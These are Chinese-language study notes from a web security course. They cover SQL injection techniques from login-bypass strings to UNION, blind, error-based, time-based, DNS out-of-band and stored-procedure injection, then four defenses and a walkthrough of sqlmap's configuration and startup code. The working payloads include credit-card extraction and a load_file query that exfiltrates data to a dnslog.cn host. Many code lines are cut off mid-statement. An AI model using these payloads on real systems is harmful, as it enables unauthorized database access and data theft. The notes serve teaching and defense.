> 原文 p143：**"并非所有 SQL 注入漏洞都会触发显性的系统报错。许多时候我们也会遇见 `500 Server Error` 或者系统的自定义报错界面，这时我们就需要考虑使用盲注或是其他攻击方式。"**

#### 经典起手式（p143-p145）

**原始语句**：

```sql
SELECT * FROM users WHERE username='$username' AND password='$password';
```

**第一版构造**：

```text
$username = 1' or '1' = '1
$password = 1' or '1' = '1
```

代入后：

```sql
SELECT * FROM users WHERE username='1' or '1' = '1' AND password='1' or '1' = '
```

→ **不管 `or` 和 `AND` 操作符谁的优先级高，`WHERE` 语句的条件都是永远为真的**，因此可以实现认证过程绕过。

**升级后的语句（非常常见）**：

```sql
SELECT count(*) FROM users WHERE ((username='$username') AND (password=MD5('$pa
```

**升级点**：① `username` 部分**新增了括号**；② 处理 `password` 时选择了 **MD5 散列结果**进行比较；③ **统计了查询结果的数量**。

→ 上一版的构造**无法生效**。此时构造新参数需要解决**三个问题**：

| # | 问题 | 解决手段 |
|---|---|---|
| 1 | 括号的闭合 | 在 `username` 中用 `'))` 闭合 |
| 2 | `password` 部分的比对 | 用 `--` 注释掉 |
| 3 | 确保查询数量为 1 | 用 `LIMIT 1` |

**新构造**：

```text
$username = 1' or '1' = '1')) LIMIT 1 --
$password = test
```

代入后：

```sql
SELECT count(*) FROM users WHERE ((username='1' or '1' = '1')) LIMIT 1 --') AND
```

→ **同时满足 3 个限制条件，成功实现 SQL 注入攻击**。

#### 用 AND 判断注入点（p145）

**常见 CMS 帖子链接**：

```text
https://example.com/article.php?id=1
```

**将 `id` 参数设置为 `1 AND 1=0`**：

```sql
SELECT * from articles WHERE article_id = 1 AND 1=0;
```

**判定逻辑**：在已知【id=1 帖子】存在的情况下，**如果该页面无法显示内容，就说明 `1 AND 1=0` 中后半部分的 False 结果参与了运算**，依此可以判断 SQL 注入漏洞的存在。

#### 数据库信息获取（p145-p147）

**为什么需要**：虽然 SQL 语句相对标准化，但**每种 DBMS 在特殊指令、获取数据操作等方面都会有一些差异**，因此实际 SQL 注入过程中需要考虑到数据库差异使用不同的语法。

###### 通过报错特征判断数据库类型（p146）

| 数据库 | 报错特征 |
|---|---|
| **MySQL** | `You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version ...` |
| **MS SQL Server** | `Microsoft SQL Native Client error ...` |
| **PostgreSQL** | `Query failed: ERROR: syntax error at or near ...` |

###### 获取数据库种类与版本号（p146）

```sql
SELECT @@version; -- Microsoft, MySQL
SELECT * FROM v$version; -- Oracle
SELECT version(); -- PostgreSQL
```

###### 获取表与表结构（p146-p147）

> [!note] 关键结论
> 数据库中有一张表存储了这些信息，这张表是 **`information_schema`**。

```sql
SELECT * FROM information_schema.tables;
SELECT * FROM information_schema.columns WHERE table_name = 'users';
SELECT * FROM all_tables; -- For Oracle
SELECT * FROM all_tab_columns WHERE table_name = 'USERS'; -- For Oracle
```

#### 总结与思考题（p147-p148）

**SQL 注入影响的两个方面**：① 影响**数据查询逻辑**，使攻击者能够越权访问数据库数据；② 通过**篡改数据查询逻辑**进而修改 SQL 语句执行过程。

**发现注入点的方法**：在了解应用系统的完整接口以及接收的参数清单后，**有针对性地逐一进行注入点排查**；比较经典的注入点验证方案有 **`'` 和 `;`**，以及 **`AND` 和 `OR`**。

**关于利用方式**：SQL 注入招式繁多，但**有着完整的体系和套路**，熟练掌握之后完全可以"一招鲜吃遍天"。起手式阶段最主要的组合拳就是 **`AND` 和 `OR`、`'` 和 `--`**；第一招打完之后，为了给高级招式做铺垫，要学习下一招——**知己知彼**，通过利用 **`information_schema`** 获取数据库中包含的表以及对应的表结构。

> [!question] 思考题（原文）
> 你可以尝试使用 MiTuan 靶场中的 **Sqlilabs** 完成基本的"起手式"和"知己知彼"这两招吗？

> [!note] 留言观点（读者 DoHer4S，p148）
> 1. 实际生产环境很多业务需要**联合查询（Union Select）**，这种 SQL 经常容易携带额外信息，也是 DVWA 上经典的注入演示语句；
> 2. **硬件 WAF 如果仅仅根据静态 URL 携带的参数判断是否 SQL 注入，很容易引起误报**；作者（读者）认为硬件 WAF 最终会被嵌入著名开源引擎的**软件 WAF（如 ModSecurity）**替代，甚至可以用 Lua 在 Nginx 上自定义；
> 3. 结论：**"一劳永逸的方法（购买安全厂商的硬件设备）永远不是解决方法，只能是临时抱佛脚。"**

---

### 13 注入（下）：SQL 注入技战法及相关安全实践（p150）

> [!tip] 本讲定位
> 开篇类比：即使同为 SQL 注入漏洞，**由于攻击过程中可利用的条件和限制不同，所能采取的攻击方式也有差异**——就像篮球比赛中同样是上篮，由于防守队员不同、防守人数不同，会有不同的动作。
> 本讲给出**六种注入技法**与**四种防御方案**，是全书 SQL 注入部分的核心。

#### 六种注入技巧总览（p151-p157）

| 技法 | 适用条件 | 关键手段 |
|---|---|---|
| **联合注入（UNION）** | `SELECT` 语句中存在可用注入点 | `UNION ALL` + `ORDER BY` 探字段数 + `null` 探字段类型 |
| **盲注（BOOLEAN）** | 有注入但响应**不包含 SQL 查询结果或报错详情**，且**应用能根据"是否查询到内容"做出不同响应** | `SUBSTRING` / `ASCII` / `LENGTH` 逐字符枚举 |
| **报错注入** | 应用**不会因为查询是否返回数据而做出不同反馈**（布尔注入失效） | 故意触发数据库报错（如 `1/0` 除零） |
| **时间盲注（时延注入）** | 应用**具备很好的错误处理逻辑**，响应不产生异常（报错注入失效） | `IF(condition, SLEEP(10), ...)` 控制响应延时 |
| **DNS 带外注入** | 应用程序**异步执行**（原始线程处理请求，另一线程执行 SQL 查询） | `load_file` + UNC 路径 + 泛域名解析 + DNSLog |
| **存储过程注入** | 存储过程中存在**字符串拼接** | 拼接后的 SQL 被 `exec()` 执行 |

#### 联合注入（UNION 注入）（p151-p153）

**原理**：当 `SELECT` 语句中存在可以使用的 SQL 注入漏洞时，用联合注入方法**将两个查询合并为一个结果或结果集**——在完成原始数据查询后**再进行一次查询**，并将新的结果加入到原始查询的结果中。

**原始查询**：

```sql
SELECT Name, Phone, Address FROM Users WHERE Id=$id
# http://www.example.com/product.php?id=10
```

**把 `id` 的值设为**：

```sql
1 UNION ALL SELECT creditCardNumber,1,1 FROM CreditCardTable
```

**完整语句**：

```sql
SELECT Name, Phone, Address FROM Users WHERE Id=1 UNION ALL SELECT creditCardNu
```

###### 两个必须掌握的细节（原文特别说明）

**① `ALL` 的作用**：**防止我们添加的联合查询结果和原本的结果一致，导致其被过滤掉无法显示**。添加 `ALL` 之后，**即使联合查询的结果与原本的查询一致，也会返回两条一致的查询结果**，从而方便判断攻击效果。

**② 占位数据**：除了选择查询 `creditCardNumber`，还添加了**两个常数 `1`**。原因是原本查询的输出就包含三个字段（`Name`、`Data`、`Age`，其中 `Data` 与 `Age` 都是常数类型字段）。**在使用联合查询中，需要保证前后查询的字段数量、数据类型对应一致**，`1` 就是为满足该需求。

> [!warning] 前置条件（原文 p152）
> **"为了使用联合注入，我们需要提前知道原本查询的字段数量以及值的类型。"**

###### 探字段数量：`ORDER BY`

```sql
SELECT Name, Phone, Address FROM Users WHERE Id=1 ORDER BY 10
```

**原理**：`ORDER BY 10` 意味着将获取的数据**按照第十个字段来进行排序**。如果**字段个数不足十个，就会报错**；如果能正常获得输出，就能推断出**字段个数不少于十个**。**通过递增修改 `ORDER BY` 后的值**，就可以成功推断出字段的个数。

###### 探字段类型：`null`

```sql
SELECT Name, Phone, Address FROM Users WHERE Id=1 UNION ALL SELECT 1,null,null
```

**原理**：在联合查询中，**如果联合查询前后输出的字段类型不一致，就会报错**。可以利用这一点通过 `null` 来判断字段的类型——**因为 `null` 可以匹配任意类型**，所以 `Phone` 和 `Address` 的类型匹配不会出现问题，从而能专心判断第一个字段 `Name` 的类型。

**判定流程**：如果能获得正常输出，就表明 `Name` 字段的类型是**整数**；如果报错，就将 `1` 改为其他类型的数据继续判断。**在获取到 `Name` 的类型后，重复该过程**继续判断其它字段类型，直到获取到所有字段的类型信息。

###### 应对 `LIMIT` 只显示第一条

如果系统开发者用了 `LIMIT` 来限制查询结果，**让应用只显示第一条查询结果**，就会导致即使成功注入，依然只能获得原本查询的信息。

**解决**：**对系统原本查询的参数赋予不存在的值**，使我们添加的联合查询成为**唯一能够获取到结果的查询**。

```sql
SELECT Name, Phone, Address FROM Users WHERE Id=99999 UNION ALL SELECT creditCa
```

#### 盲注（BOOLEAN 注入）（p153-p154）

**适用场景**：当应用可以受到注入攻击，但**反馈的响应内容不包含相关的 SQL 查询结果或者数据库报错详细信息**时，联合注入变得无效，此时使用盲注。

**前提**：如果应用**可以根据"是否查询到内容"这一点进行不同的响应**，就可以使用盲注。例如网站设计者制作了一个错误界面，**不返回 SQL 语句的具体错误信息，而是仅仅返回错误代码（如 `HTTP 500`）**。

**三个重要处理函数（p153）**：

```sql
SUBSTRING(text, start, length)
# 在“text”中从索引为“start”开始截取长度为“length”的子字符串，如果“start”的索引超出了“text

ASCII(char)
# 获取“char”的 ASCII值，如果“char”为“null”，那么该函数返回值是0。

LENGTH(text)
# 获取“text”字符串的长度。
```

**逐字符枚举示例**（判断 `username` 的第一个字符的 ASCII 值是否为 97）：

```sql
SELECT field1, field2, field3 FROM Users WHERE Id='1' AND ASCII(SUBSTRING(usern
```

**判定**：如果得到了正确的回应，就说明 `username` 的 ASCII 值为 97，通过查询 ASCII 表就可以获得对应的字符值，之后继续判断 `username` 的后续字符。**如果得到错误回应，就把 ASCII 的值进行更换，直到换为正确回应为止。**

**如何区分"正确回应"和"错误回应"（造基准）**：

```sql
SELECT field1, field2, field3 FROM Users WHERE Id='1' OR '1' = '1'
SELECT field1, field2, field3 FROM Users WHERE Id='1' AND '1' = '2'
```

> 第一句恒真（正确回应基准），第二句恒假（错误回应基准），通过对比把它们区分开来。

**如何判断何时停止（判断是否到末尾）**：

```sql
SELECT field1, field2, field3 FROM Users WHERE Id='1' AND LENGTH(username)=N AN
```

**判定**：在判断 `username` 值的第 N 位的过程中，**如果该位的 ASCII 值等于零**，就需要判断 `username` 是否到了末尾。如果得到正确回应，就不需要继续向后判断（说明已获取到正确的 `username`）；**如果是错误回应，说明我们很有可能遇到了 `null` 字符，需要继续向后判断**，直到该查询得到正确回应为止。

#### 报错注入（p154-p155）

**适用场景**：如果应用系统**不会因为查询是否返回数据而进行不同的反馈**，布尔注入就会失效，此时尝试报错注入。

**原理**：为了提取出数据库内的信息，报错注入会**故意执行一些导致数据库报错的行为，并将这些信息显示在报错页面上**。

**前提**：报错注入的函数调用与错误触发方式**与具体的数据库管理系统以及版本相关**，所以在注入之前需要确认数据库管理系统的相关信息。

**探测 payload（是否可用报错注入）**：

```text
http://www.example.com/product.php?id_product=10' AND (SELECT CASE WHEN (1=1) T
http://www.example.com/product.php?id_product=10' AND (SELECT CASE WHEN (1=2) T
```

**判定逻辑**：
- 第一个 payload 会运行 **`1/0`**，这会导致 SQL 产生报错；
- 第二个 payload **不会运行 `1/0`**，导致 SQL 不会产生报错；
- **分别尝试上述注入，通过应用是否会产生不同的响应来做出判断**。如果会产生响应，就可以使用报错注入。

**实战示例**：假设 `Users` 表中有 `Username` 以及 `Password` 两个字段，已知存在一个用户名为 `Administrator`，现在想要猜测他的密码。
利用上述 payload **判断密码首字母的 ASCII 码是否大于 `m` 的 ASCII 码**。如果大于，那么就会运行 `1/0`，**这会引起除零错误**，否则就不会引起错误。**类似于布尔注入的方法，通过不断尝试来获取到 `Password` 的值。**

#### 时间盲注（时延注入）（p155-p156）

**适用场景**：如果应用系统**具备很好的错误处理逻辑**，这样在响应请求时**不会产生异常**，报错注入就会失效。此时尝试时间盲注。

**底层逻辑**：**攻击者通过控制注入的参数，能够获得服务器的响应延时控制权**。这种注入方式与数据管理系统相关，具体实施需要确认数据管理系统的信息。

**示例**：

```sql
SELECT * FROM products WHERE id_product=$id_product
# http://www.example.com/product.php?id_product=10 AND IF(version() like ‘5%’, 
```

**效果**：攻击者**先检查 MySQL 的版本是否为 5，如果判断为真，则让服务器延时十秒返回结果**。

> [!warning] 时间盲注的优缺点（原文 p160 总结）
> - **优点**：**适用于上述所有限制条件全部存在的情况，因此具备很强的适应性**；
> - **缺陷**：**需要大量的时间消耗**才能完成完整攻击过程。

#### DNS 带外注入（p156-p157）

**适用场景**：在盲注的情况下，假设**应用程序是异步执行的**——应用程序需要在**原始线程**处理用户的请求，并同时在**另一个线程**使用跟踪 cookie 执行 SQL 查询——这时前面提到的注入方法都会失效。

###### 前置知识：泛域名解析

**定义**：**`*.` 的所有域名解析到同一 IP**。举个例子，`talentsec.cn` 指向了一个 IP，在使用了泛域名解析技术的情况下，**`test.talentsec.cn` 也会指向同一个 IP 地址**。

###### 原理

DNS 带外注入是**使用不同通道检索数据的技术**（例如，建立 HTTP 连接将结果发送到 Web 服务器等）。这个方法**使用 DBMS 的功能，执行带外连接，并将注入查询的结果作为请求的一部分传递给攻击者**。和报错注入类似，每个数据库管理系统有自己独有的功能函数，需要确认数据库管理系统的信息。

**示例 payload**：

```sql
SELECT * FROM products WHERE id_product=$id_product
#http://www.example.com/product.php?id_product=10 and load_file(concat('\\\\',(
```

**payload 拆解（原文解释）**：
- 该 payload 使用了 **`load_file`** 函数，该函数在这里可以通过 **UNC 路径读取远程机器上的文件**；
- 它的参数是用 **`concat`** 函数拼接起来的 UNC 路径；
- **由于 `\` 代表了转义的意思，所以实际拼接为 `\\{query_result}.af13zg.dnslog.cn\aa.txt`**，其中 `{query_result}` 为查询的结果；
- **根据泛域名解析原理，该请求会被 `afl3zg.dnslog.cn` 记录下来**；
- `afl3zg.dnslog.cn` 是在 **DNSLog Platform** 上生成的一个域名，借助它可以观察到外带的结果。**域名生成之后，点击刷新记录，就可以显示出它接收到的访问信息，其中就包括了我们的查询结果。**

> [!warning] 原文笔误
> 原文中域名出现两种写法：**`af13zg.dnslog.cn`**（拼接表达式中）与 **`afl3zg.dnslog.cn`**（解释中，`l1` vs `l3`）。**原文此处不一致，如实标注。**

> [!note] 三种"无回显"注入的选择路径（原文 p160 的递进逻辑）
> 查询结果**能影响响应页面** → **布尔注入**；
> 查询结果**完全不能影响响应页面** → 三种新技巧：
> - **报错注入**：适用于**没有标准化处理 SQL 查询错误**的应用系统；
> - **时间盲注**：适用于**上述所有限制条件全部存在**的情况（适应性最强，但耗时）；
> - **DNS 带外注入**：**时间盲注的优化版**——**不需要大量的时间消耗**，通过 SQL 命令执行和网络信息传递，就可以将数据直接携带到外部监听端，达到**快速获取受限环境数据**的效果。

#### 存储过程注入（p157）

**风险来源**：在存储过程中，如果应用系统使用和用户交互式的 SQL 输入，程序就必须考虑注入风险；**开发人员需要严格判断用户输入的合法性**。如果风险不清理，**存储过程就可能会被用户输入的恶意代码污染**。

**示例代码**：

```sql
Create
procedure get_report @columnamelist varchar(7900)
As
Declare @sqlstring varchar(8000)
Set @sqlstring  = 'Select * ' + @columnamelist + ' from ReportTable'
exec(@sqlstring)
Go
```

**恶意输入**：

```sql
from users; update users set password = ‘password’; select *
```

**后果**：上述代码会把用户的输入赋值给 `@sqlstring`，在之后的存储过程中执行，**导致所有用户的密码更改为 `password`**。

> [!note] 归属
> 原文 p160：**"上述 SQL 注入影响的都是应用系统层，而存储过程注入则直接影响数据库层。由于存储过程引入了字符串拼接，导致 SQL 注入问题被引入，其漏洞原理和利用方式都与常规的应用系统层 SQL 注入相似。"**

#### 如何防御（p157-p159）

> [!note] 核心方案
> **虽然 SQL 注入攻击方式多变，但是在防御角度确有一种"以不变应万变"的防御方案——参数化查询（预编译）。**

###### 方案 1：参数化查询（预编译）

**原理**：采用参数化查询的 SQL 语句会**预先编译好**，SQL 引擎会预先进行**语法分析、产生语法树以及生成执行计划**。经过这些预处理，**后面无论输入什么，都只会被当作字符串字面值参数，并不会影响 SQL 的语法结构**。

**易受攻击的字符串拼接版本**：

```java
String query = "SELECT account_balance FROM user_data WHERE user_name = " + req
try {
   Statement statement = connection.createStatement( ... );
   ResultSet results = statement.executeQuery( query );
}
```

**修复后的参数化版本**：

```java
String custname = request.getParameter("customerName");
String query = "SELECT account_balance FROM user_data WHERE user_name = ?";
PreparedStatement pstmt = connection.prepareStatement( query );
pstmt.setString(1, custname);
ResultSet results = pstmt.executeQuery();
```

> [!warning] 参数化查询的边界（高频考点）
> 参数化查询**只适用于将用户输入代入参数值的情况**：当不信任的输入作为**数值**出现在查询语句中时比较适合用参数化查询处理，比如 **`WHERE` 语句以及 `INSERT` 或 `UPDATE` 语句中出现的值**。
> **但是，当不信任的输入出现在查询语句其他位置，这种方法就不再适用了**——例如**表名、字段名或者 `ORDER BY` 语句中**。

###### 方案 2：存储过程（标准存储过程编程构造）

存储过程中也存在 SQL 注入的安全问题，可以在存储过程中**用标准存储过程编程构造**。它的效果**类似于参数化查询**，要求**开发人员只构建带有自动参数化参数的 SQL 语句**。存储过程的 SQL 代码是在**数据库本身定义和存储**的，然后在应用程序中调用。

```java
// This should REALLY be validated
String custname = request.getParameter("customerName");
try {
 CallableStatement cs = connection.prepareCall("{call sp_getAccountBalance(?)}
 cs.setString(1, custname);
 ResultSet results = cs.executeQuery();
 // … result set handling
} catch (SQLException se) {
 // … logging and error handling
}
```

###### 方案 3：白名单（输入验证）

**适用场景**：如果在 SQL 查询中使用了**绑定变量**，比如**表或列的名称**，以及**排序、顺序指示符（`ASC` 或 `DESC`）**，此时**输入验证是最合适的防御方案**。

**原则**：通常**表或列的名称应该来自代码而不是用户**；但是如果用户参数值被用于指明不同的表名和列名，那么**参数值应该映射到合法或是预期的表名或列名**，以确保用户的输入在经过验证之后才会出现在查询中。

```java
String tableName;
switch(PARAM):
 case "Value1": tableName = "fooTable";
                break;
 case "Value2": tableName = "barTable";
                break;
 // ...
 default      : throw new InputValidationException("unexpected value provided 
```

→ 示例中的 `tableName` 可以直接加到 SQL 查询中，**因为它现在是这个查询中表名的合法预期值之一**。

###### 方案 4：转义（最后手段）

**定位**：**当上述方法都不可行时**才使用。**此技术只应作为最后的手段使用，一般只建议在实现输入验证不符合成本效益时考虑使用。因为与其他防御相比，这种方法很脆弱，我们并不能保证它会在所有情况下成功阻止 SQL 注入。**

**原理**：每个 DBMS 都支持一种或多种**针对特定查询类型的字符转义方案**；如果从正在使用的数据库的转义方案出发，**转义所有用户提供的输入**，那么 DBMS 就不会将该输入与开发人员编写的 SQL 代码混淆，从而避免 SQL 注入漏洞的发生。

```java
#ESAPI数据库编解码器非常简单,对于Oracle的使用示例为：
#ESAPI.encoder().encodeForSQL( new OracleCodec(), queryparam );
#下面是一个Oracle的动态查询代码
String query = "SELECT user_id FROM user_data WHERE user_name = '"
             + req.getParameter("userID")
             + "' and user_password = '" + req.getParameter("pwd") +"'";
try {
   Statement statement = connection.createStatement( … );
   ResultSet results = statement.executeQuery( query );
}
#使用转义会使得这段代码可以抵御SQL注入
Codec ORACLE_CODEC = new OracleCodec();
String query = "SELECT user_id FROM user_data WHERE user_name = '"
+ ESAPI.encoder().encodeForSQL( ORACLE_CODEC, req.getParameter("userID"))
+ "' and user_password = '"
+ ESAPI.encoder().encodeForSQL( ORACLE CODEC, req.getParameter("pwd")) +"'";
```

> [!warning] 原文笔误
> 最后一行 `ESAPI.encoder().encodeForSQL( ORACLE CODEC, ...` 中 **`ORACLE CODEC` 缺少下划线**（应为 `ORACLE_CODEC`，与上一行及 `Codec ORACLE_CODEC = new OracleCodec();` 一致）。**原文此处笔误，如实标注。**

###### 四种防御方案对比（p160-p161）

| 方案 | 适用位置 | 优点 | 局限 |
|---|---|---|---|
| **参数化查询（预编译）** | 参数**值**（`WHERE`/`INSERT`/`UPDATE` 中的值） | **最主流也是最好用**；能极大程度防御 SQL 注入 | 无法用于**表名、字段名、`ORDER BY`** 等位置 |
| **白名单** | 表名、列名、`ASC`/`DESC` | 很好且很**安全** | **局限性较大** |
| **存储过程（标准构造）** | 数据库层 | 效果类似参数化查询 | 需开发人员只构建带自动参数化参数的语句 |
| **转义** | 兜底 | 满足**个性化需求** | **脆弱**——不能保证在所有情况下都抵御 SQL 注入；只应作最后手段 |

#### 总结与思考题（p160-p161）

**六种常见 SQL 注入方式回顾**：联合注入（UNION）、盲注（BOOLEAN 注入）、报错注入、时间盲注、DNS 带外注入、存储过程注入。

> [!question] 思考题（原文）
> 你可以尝试使用本节课程讲述的 SQL 攻击方式完成 MiTuan 的【**专项 · SQL 注入**】训练吗？

---

### 14 自动化注入神器（一）：sqlmap 的设计思路解析（p163）

> [!tip] 本讲定位
> 开场用"扫地机器人"做类比：绕过技巧多种多样、几乎不可能全部记住，就算记住了一一尝试也需要很多时间——**当问题出现时，我们常常会创造出一种工具来解决对应的问题**，这个工具就是 **sqlmap**。
> 本讲目标：**获取代码 → 搭建环境 → 认识关键文件 → 梳理初始化流程**。作者强调"不仅要掌握如何使用 sqlmap，更要学习它的设计思想和工作原理"。

#### 什么是 sqlmap（p164）

**定义**：sqlmap 是一个帮助我们**自动检测 sql 注入是否存在**的测试工具，它会**使用不同注入方法进行测试**，并将测试结果展示给我们，供我们利用。

**它使用的注入方法**（都是前面学过的内容）：**联合注入、时延注入、布尔盲注、报错注入和堆查询注入**。

**生态指标**：超过 **4k 的 fork 数量**，以及**高频的源码更新**。

> [!note] 原文提醒：硬币的两面
> "就像一枚硬币的两面，这种优势也会伴随一些问题，比如**给我们阅读源代码增加了难度**。而我们要想真正去理解、掌握这款工具，就必须要迎难而上，对它的源代码进行剖析。"

#### 代码获取与环境搭建（p165-p166）

```bash
git clone https://github.com/sqlmapproject/sqlmap
cd sqlmap
```

> 原文提示：该过程需要访问外网，克隆速度会较为缓慢，可借助一些代理工具加速。

**版本说明**：本讲分析的 sqlmap 版本是 **1.6**，于 **2022 年初**发布；相比于上一代 **1.5.12** 版本，**只是修复了几个编码异常，并且替换版本信息，并没有什么重大的改动**。因此学习两个大版本的代码都是可以的。

**运行环境**：

```bash
python3 -m venv venv
```

- 分析环境是 **python3.10.1**；
- 新建虚拟解释环境的目的是**有利于运行环境的隔离**，防止其他环境因素干扰 sqlmap 的执行过程。

#### 配置文件：sqlmap.conf（p166-p167）

`[Target]` 段的关键配置项（原文原样保留）：

```ini
# At least one of these options has to be specified to set the source to
# get target URLs from.
[Target]
# Target URL.
# Example: http://192.168.1.121/sqlmap/mysql/get_int.php?id=1&cat=2
url =
# Direct connection to the database.
# Examples:
#   mysql://USER:PASSWORD@DBMS_IP:DBMS_PORT/DATABASE_NAME
#   oracle://USER:PASSWORD@DBMS_IP:DBMS_PORT/DATABASE_SID
direct = 
# Parse targets from Burp or WebScarab logs
# Valid: Burp proxy (http://portswigger.net/suite/) requests log file path
# or WebScarab proxy (http://www.owasp.org/index.php/Category:OWASP_WebScarab_P
# 'conversations/' folder path
logFile = 
# Scan multiple targets enlisted in a given textual file
bulkFile =
# Load HTTP request from a file
# Example (file content): POST /login.jsp HTTP/1.1\nHost: example.com\nUser-Age
requestFile = 
```

| 配置项 | 含义 |
|---|---|
| `url` | 目标 URL |
| `direct` | **直连数据库**（如 `mysql://USER:PASSWORD@DBMS_IP:DBMS_PORT/DATABASE_NAME`） |
| `logFile` | 从 **Burp 或 WebScarab** 的日志中解析目标 |
| `bulkFile` | 从给定文本文件中扫描多个目标 |
| `requestFile` | 从文件中加载 HTTP 请求 |
| `os` | **强制指定后端 DBMS 的操作系统**（`linux` / `windows`） |

> [!note] 性能优化点（原文 p167）
> **"在配置文件中可以设置 OS 配置项，sqlmap 就无需探测操作系统的类型了，这样就可以帮助我们在一些特定情况下优化 sqlmap 的执行速度。"**

```ini
# Force back-end DBMS operating system to provided value. If this option is
# set, the back-end DBMS identification process will be minimized as
# needed.
# If not set, sqlmap will detect back-end DBMS operating system
# automatically by default.
# Valid: linux, windows
os = 
```

#### SQL 注入三步与两个关键配置文件（p168-p170）

**手动 SQL 注入攻击的三步**：
1. **寻找注入点**；
2. **选择闭合参数的位置**；
3. **根据需求选择合适的 payload**。

> **sqlmap 与手动 SQL 注入的思想相似**：程序可以直接从请求的参数中获取到注入点位置的信息，而**闭合参数的位置和 payload 的选择则会因为它们的多样性变得略微复杂**。

###### 配置文件 1：`data/xml/boundaries.xml`（闭合参数）

**闭合参数示例**：

```sql
SELECT id FROM users WHERE name = '$name';
```

→ 想要对其进行注入，就需要**将 `name` 参数闭合**。

**`boundaries.xml` 的结构说明（原样保留）**：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!--
Tag: <boundary>
   How to prepend and append to the test ' <payload><comment> ' string.
   Sub-tag: <level>
       From which level check for this test.
       Valid values:
           1: Always (<100 requests)
           2: Try a bit harder (100-200 requests)
           3: Good number of requests (200-500 requests)
           4: Extensive test (500-1000 requests)
           5: You have plenty of time (>1000 requests)
   Sub-tag: <clause>
       In which clause the payload can work.
       NOTE: for instance, there are some payload that do not have to be
       tested as soon as it has been identified whether or not the
       injection is within a WHERE clause condition.
......
```

| 子标签 | 含义 | 取值 |
|---|---|---|
| `<boundary>` | **如何在 `' <payload><comment> '` 字符串前后追加内容**（即"如何闭合"） | — |
| `<level>` | 该测试从哪个等级开始检查 | **1**：Always（<100 requests）<br>**2**：Try a bit harder（100-200）<br>**3**：Good number（200-500）<br>**4**：Extensive test（500-1000）<br>**5**：You have plenty of time（>1000） |
| `<clause>` | **payload 在哪个 SQL 子句中生效** | 例如：一旦确认注入点在 `WHERE` 子句条件内，某些 payload 就不必再测 |

###### 配置文件 2：`data/xml/payloads/`（payload 文件夹）

该文件夹储存有**不同注入攻击类型的 payload 信息**。**该文件夹下的每一个文件都与程序中一个重要的结构 `test` 息息相关**——它是**一个 payload 的基本信息单元**，每个 `test` 里面包含了一个完整 payload 需要的信息，**sqlmap 发送的攻击载荷就是在此基础上进行加工得出的**。

**`boolean_blind.xml` 中的完整 test 结构（原样保留）**：

```xml
<test>
       <title>AND boolean-based blind - WHERE or HAVING clause (MySQL comment)
       <stype>1</stype>
       <level>3</level>
       <risk>1</risk>
       <clause>1</clause>
       <where>1</where>
       <vector>AND [INFERENCE]</vector>
       <request>
           <payload>AND [RANDNUM]=[RANDNUM]</payload>
           <comment>#</comment>
       </request>
       <respons e>
           <comparison>AND [RANDNUM]=[RANDNUM1]</comparison>
       </response>
       <details>
           <dbms>MySQL</dbms>
       </details>
   </test>
```

**test 结构字段释义**：

| 字段 | 含义 |
|---|---|
| `<title>` | 攻击名称（此处为"AND boolean-based blind - WHERE or HAVING clause (MySQL comment)"） |
| `<stype>` | 注入类型编号（此处为 `1`） |
| `<level>` / `<risk>` | 检测等级（`3`）与风险等级（`1`） |
| `<clause>` / `<where>` | 生效的 SQL 子句 / 位置 |
| `<vector>` | **注入向量模板**：`AND [INFERENCE]` |
| `<request><payload>` | 实际请求载荷：`AND [RANDNUM]=[RANDNUM]` |
| `<request><comment>` | 注释符：`#`（MySQL 注释） |
| `<response><comparison>` | **对照载荷**：`AND [RANDNUM]=[RANDNUM1]`（用于与 payload 响应做布尔对比） |
| `<details><dbms>` | 关联数据库：`MySQL` |

> [!warning] 原文笔误
> 上例中 `boolean_blind.xml` 的 `<response>` 标签在原文里写作 **`<respons e>`**（中间多了一个空格）。**原文此处排版错误，如实标注**；按标准 sqlmap 源码应为 `<response>`。

> [!note] 关键结论
> **`[RANDNUM]` 与 `[RANDNUM1]` 的对照设计**是布尔盲注自动化的核心：payload 恒真、comparison 恒假，二者响应不同 ⇒ 存在布尔型注入。这与第 13 讲"用 `OR '1'='1` / `AND '1'='2` 造基准"是同一思想的工程化实现。

#### 初始化过程（p170-p179）

**四个步骤**：**环境初始化、命令行参数的解析、全局变量的赋值，以及运行环境的检查**。

###### 入口：`sqlmap.py` 的 `main`

```python
if __name__ == "__main__":
   try:
       main()
   except KeyboardInterrupt:
       pass
   except SystemExit:
       raise
   except:
       traceback.print_exc()
   finally:
       if threading.active_count() > 1:
           os._exit(getattr(os, "_exitcode", 0))
       else:
           sys.exit(getattr(os, "_exitcode", 0))
else:
   __import__("lib.controller.controller")
```

###### 两个全局数据容器：`conf` 与 `kb`

```python
from lib.core.data import conf
from lib.core.data import kb
```

```python
# object to share within function and classes command
# line options and settings
conf = AttribDict()
# object to share within function and classes results
kb = AttribDict()
```

| 容器 | 用途 |
|---|---|
| **`conf`** | 存储**命令行选项与设置**（command line options and settings） |
| **`kb`** | 存储**结果与运行中间数据**（object to share within function and classes results） |

原文说明：**"sqlmap 的结果信息、注入信息、控制信息都是通过它们进行读写来完成程序的执行的。"**

**`AttribDict` 的关键设计**：这是作者自己封装的类，**封装的主要目的是实现深拷贝（`__deepcopy__`）这个魔法函数**。通过这种方式，**Python 内部数据的拷贝操作会被大大优化**。

```python
class AttribDict(dict):
     ......
   def __deepcopy__(self, memo):
       retVal = self.__class__()
       memo[id(self)] = retVal
       for attr in dir(self):
           if not attr.startswith('_'):
               value = getattr(self, attr)
               if not isinstance(value, (types.BuiltinFunctionType, types.Func
                   setattr(retVal, attr, copy.deepcopy(value, memo))
       for key, value in self.items():
           retVal.__setitem__(key, copy.deepcopy(value, memo))
       return retVal
```

###### `main()` 的主干（p171-p178）

```python
def main():
   try:
       dirtyPatches()
       resolveCrossReferences()
       checkEnvironment()
       setPaths(modulePath())
       banner()
       args = cmdLineParser()
       cmdLineOptions.update(args.__dict__ if hasattr(args, "__dict__") else a
       initOptions(cmdLineOptions)
       if checkPipedInput():
           conf.batch = True
       if conf.get("api"):
           from lib.utils.api import StdDbOut
           from lib.utils.api import setRestAPILog
           sys.stdout = StdDbOut(conf.taskid, messagetype="stdout")
           sys.stderr = StdDbOut(conf.taskid, messagetype="stderr")
           setRestAPILog()
       conf.showTime = True
       dataToStdout("[!] legal disclaimer: %s\n\n" % LEGAL_DISCLAIMER, forceOu
       dataToStdout("[*] starting @ %s\n\n" % time.strftime("%X /%Y-%m-%d/"), 
       init()
```

**五个初始化函数（原文注释）**：

```python
       dirtyPatches()  # 补丁函数
